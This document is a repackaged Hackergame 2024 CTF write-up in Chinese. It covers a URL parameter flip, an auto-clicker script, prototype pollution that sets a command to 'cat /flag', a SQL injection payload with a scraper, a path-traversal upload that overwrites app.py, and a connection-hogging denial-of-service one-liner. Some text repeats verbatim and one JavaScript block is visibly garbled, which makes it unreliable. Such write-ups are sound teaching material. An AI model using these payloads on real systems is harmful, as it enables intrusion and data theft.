# Hackergame 2024 Writeup (MadCroiX | 狂暴傀影组长 #余胜军说CTF)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-97D9219D7961ED3B`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/madcroix/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/madcroix/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

人话：进网站之后直接点“等不及了马上启动”按钮，然后把网址最后的?pass=false改成?pass=true。 得到 flag: <REDACTED_FLAG>

## Concept

人话：进网站之后直接点“等不及了马上启动”按钮，然后把网址最后的?pass=false改成?pass=true。 得到 flag: <REDACTED_FLAG>

## Objective

Reproduce the documented solution for Hackergame 2024 Writeup (MadCroiX | 狂暴傀影组长 #余胜军说CTF) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 签到
- 比大小王
- Node.js is Web Scale
- Node.js is Web Scale (command 2)

## Tools

python, file

## Phases

### analysis: 签到

人话：进网站之后直接点“等不及了马上启动”按钮，然后把网址最后的?pass=false改成?pass=true。 得到 flag: <REDACTED_FLAG>

**Expected:** Hackergame～🚩🎶哦Hackergame～🚩🎶哦Hackergame🚩🎶  
有了你😙❤️🚩，生活美好😍🙏💐，没烦恼🤷🤤🎼  
第一道签到题🌊🚩🧜‍♂️，奇妙至极✨🧞‍♂️  
按钮点击🤩👾🎮，人人赞叹你👍👍👍  
如果失败😖😭，那可不对🙅⭕️😝  
参数一改🚩😨❓，你就会吼叫😱😱🙉

### analysis: 比大小王

写了个js脚本直接自动点击，跑完就有flag了。 得到flag: <REDACTED_FLAG>

```javascript
function makeChoice(choice) {
    if (window.chooseAnswer) {
        window.chooseAnswer(choice);
    }
}

function compareAndClick() {
    const value1 = document.getElementById('value1')?.textContent;
    const value2 = document.getElementById('value2')?.textContent;
    
    if (!value1 || !value2) return;
    
    const leftNumber = parseInt(value1);
    const rightNumber = parseInt(value2);
    
    const dialog = document.getElementById('dialog');
    if (dialog.style.display !== 'none') return;
    
    if (leftNumber > rightNumber) {
        makeChoice('>');
    } else if (rightNumber > leftNumber) {
        makeChoice(' {
        compareAndClick();
    }, interval);
}

function startObserver() {
    const observer = new MutationObserver(() => {
        setTimeout(() => {
            compareAndClick();
        }, 50);
    });

    observer.observe(document.body, {
        childList: true,
        subtree: true,
        characterData: true
    });
}

setTimeout(() => {
    startObserver();
    autoComplete();
}, 5000);
```

### analysis: Node.js is Web Scale

进入网站，先看源码，发现有个 cmds 的变量。 再看endpoint，发现/execute?cmd=getsource，此时 Node.js 直接执行了cat server.js 这里尝试修改cmd的属性，那么怎么改呢？ 看一下 /set 部分 我们不妨直接走一下Object原型污染，将key设置为proto.yushengjun，value设置为cat /flag，然后访问/execute?cmd=yushengjun即可得到flag。 flag: <REDACTED_FLAG>

```javascript
cmds = {
  getsource: "cat server.js",
  test: "echo 'hello, world!'",
};
```

### analysis: Node.js is Web Scale (command 2)

进入网站，先看源码，发现有个 cmds 的变量。 再看endpoint，发现/execute?cmd=getsource，此时 Node.js 直接执行了cat server.js 这里尝试修改cmd的属性，那么怎么改呢？ 看一下 /set 部分 我们不妨直接走一下Object原型污染，将key设置为proto.yushengjun，value设置为cat /flag，然后访问/execute?cmd=yushengjun即可得到flag。 flag: <REDACTED_FLAG>

```javascript
app.post("/set", (req, res) => {
  const { key, value } = req.body;

  const keys = key.split(".");
  let current = store;

  for (let i = 0; i < keys.length - 1; i++) {
    const key = keys[i];
    if (!current[key]) {
      current[key] = {};
    }
    current = current[key];
  }

  // 设置最后一个键的值
  current[keys[keys.length - 1]] = value;

  res.json({ message: "OK" });
});
```

### analysis: PaoluGPT

不多说，上python脚本。 总共999个conversation_id，直接多线程找一下，找到flag之后，再手动点一下就行了。 得到第一个flag: <REDACTED_FLAG> 第二个flag先看题目源码。 欸🤓👆，字符串拼接，一手SQL注入走起~ 将conversation_id设置为' OR shown = true OR id=' 翻到最底下，得到第二个flag: <REDACTED_FLAG> 你问我字段哪里来？看看源码就好哩。

```python
import requests
from bs4 import BeautifulSoup
import concurrent.futures
from tqdm import tqdm

url = "https://chal01-xxxxxx.hack-challenge.lug.ustc.edu.cn:8443/list"

header = {
    "cookie": "yushengjun"
}

response = requests.get(url, headers=header)

soup = BeautifulSoup(response.text, "html.parser")
conversation_id = []
for a in soup.find_all("a"):
    if a.get("href").startswith("/view?conversation_id="):
        conversation_id.append(a.get("href").split("=")[1])

print(conversation_id)

conversation_url = "https://chal01-xxxxxx.hack-challenge.lug.ustc.edu.cn:8443/view?conversation_id="
found_flags = []

def fetch_flag(conversation_id):
    response = requests.get(conversation_url + conversation_id, headers=header)
    if "flag" in response.text:
        found_flags.append(conversation_id)
        return response.text
    return None

with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
    futures = {executor.submit(fetch_flag, id): id for id in conversation_id}
    for future in tqdm(concurrent.futures.as_completed(futures), total=len(conversation_id)):
        result = future.result()
        if result:
            print(result)

with open("found_flags.txt", "w") as f:
    for id in found_flags:
        f.write(f"{id}\n")
```

### analysis: PaoluGPT (command 2)

不多说，上python脚本。 总共999个conversation_id，直接多线程找一下，找到flag之后，再手动点一下就行了。 得到第一个flag: <REDACTED_FLAG> 第二个flag先看题目源码。 欸🤓👆，字符串拼接，一手SQL注入走起~ 将conversation_id设置为' OR shown = true OR id=' 翻到最底下，得到第二个flag: <REDACTED_FLAG> 你问我字段哪里来？看看源码就好哩。

```python
# main.py
@app.route("/view")
def view():
    conversation_id = request.args.get("conversation_id")
    results = execute_query(f"select title, contents from messages where id = '{conversation_id}'")
    return render_template("view.html", message=Message(None, results[0], results[1]))
```

### analysis: 禁止内卷

首先，这是个web题，不是math题，所以暴力枚举，根据平方差变化找flag是不可行的，详见题目源码： 所以，我们只需要用某种方式输出answers.json文件的内容即可。 仔细看源码，可以发现这里有个目录穿越漏洞 根据题干中的启动的完整命令为 flask run --reload --host 0。网站代码运行在 /tmp/web，可以知道answer.json的完整路径且命令里没写指定的文件，那么这段源码的路径就是/tmp/web/app.py，且网站实时重载，所以我们只需要上传一个被篡改后的../web/app.py的文件即可。 给app.py加个路由吧！ 将改完的 python 文件命名为yushengjun.py，然后写个请求传上去。 然后访问/yushengjun 得到flag: <REDACTED_FLAG>

```python
def get_answer():
    with open("answers.json") as f:
        answers = json.load(f)
        # 此处将负数值归零
        for idx, i in enumerate(answers):
            if i < 0:
                answers[idx] = 0
    return answers
```

### analysis: 禁止内卷 (command 2)

首先，这是个web题，不是math题，所以暴力枚举，根据平方差变化找flag是不可行的，详见题目源码： 所以，我们只需要用某种方式输出answers.json文件的内容即可。 仔细看源码，可以发现这里有个目录穿越漏洞 根据题干中的启动的完整命令为 flask run --reload --host 0。网站代码运行在 /tmp/web，可以知道answer.json的完整路径且命令里没写指定的文件，那么这段源码的路径就是/tmp/web/app.py，且网站实时重载，所以我们只需要上传一个被篡改后的../web/app.py的文件即可。 给app.py加个路由吧！ 将改完的 python 文件命名为yushengjun.py，然后写个请求传上去。 然后访问/yushengjun 得到flag: <REDACTED_FLAG>

```python
UPLOAD_DIR = "/tmp/uploads"

@app.route("/submit", methods=["POST"])
def submit():
    if "file" not in request.files or request.files['file'].filename == "":
        flash("你忘了上传文件")
        return redirect("/")
    file = request.files['file']
    filename = file.filename
    # 这里的filename如果是../开头的话，就会导致目录遍历漏洞，访问上一级目录
    filepath = os.path.join(UPLOAD_DIR, filename)
```

### analysis: 禁止内卷 (command 3)

首先，这是个web题，不是math题，所以暴力枚举，根据平方差变化找flag是不可行的，详见题目源码： 所以，我们只需要用某种方式输出answers.json文件的内容即可。 仔细看源码，可以发现这里有个目录穿越漏洞 根据题干中的启动的完整命令为 flask run --reload --host 0。网站代码运行在 /tmp/web，可以知道answer.json的完整路径且命令里没写指定的文件，那么这段源码的路径就是/tmp/web/app.py，且网站实时重载，所以我们只需要上传一个被篡改后的../web/app.py的文件即可。 给app.py加个路由吧！ 将改完的 python 文件命名为yushengjun.py，然后写个请求传上去。 然后访问/yushengjun 得到flag: <REDACTED_FLAG>

```python
@app.route("/yushengjun", methods=["GET"])
def answer():
    with open("answers.json") as f:
        answers = json.load(f)
    # answer + 65 ascii转换
    answers = "".join([chr(i + 65) for i in answers])
    flash(answers)
    return redirect("/")
```

### analysis: 动画分享

卧 槽 我 手 搓 H T T P 服 务 器 第一小题因为代码没写多线程处理，所以我们不妨写一个“流氓请求”，蹲着茅坑不拉屎，等到flag就行了。 别问我为什么用python -c，因为我用python的shebang不好使。 得到第一个flag: <REDACTED_FLAG> 第二小题我知道是CVE，并且我确信我有了一个奇妙的解法，可是这里的空间太小，写不下。

```bash
#!/bin/sh

python3 -c "import socket, time; s = socket.socket(socket.AF_INET, socket.SOCK_STREAM); s.connect(('127.0.0.1', 8000)); print('Connected.'); time.sleep(60); s.close(); print('Connection closed.')"
```

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/madcroix/README.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/madcroix/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
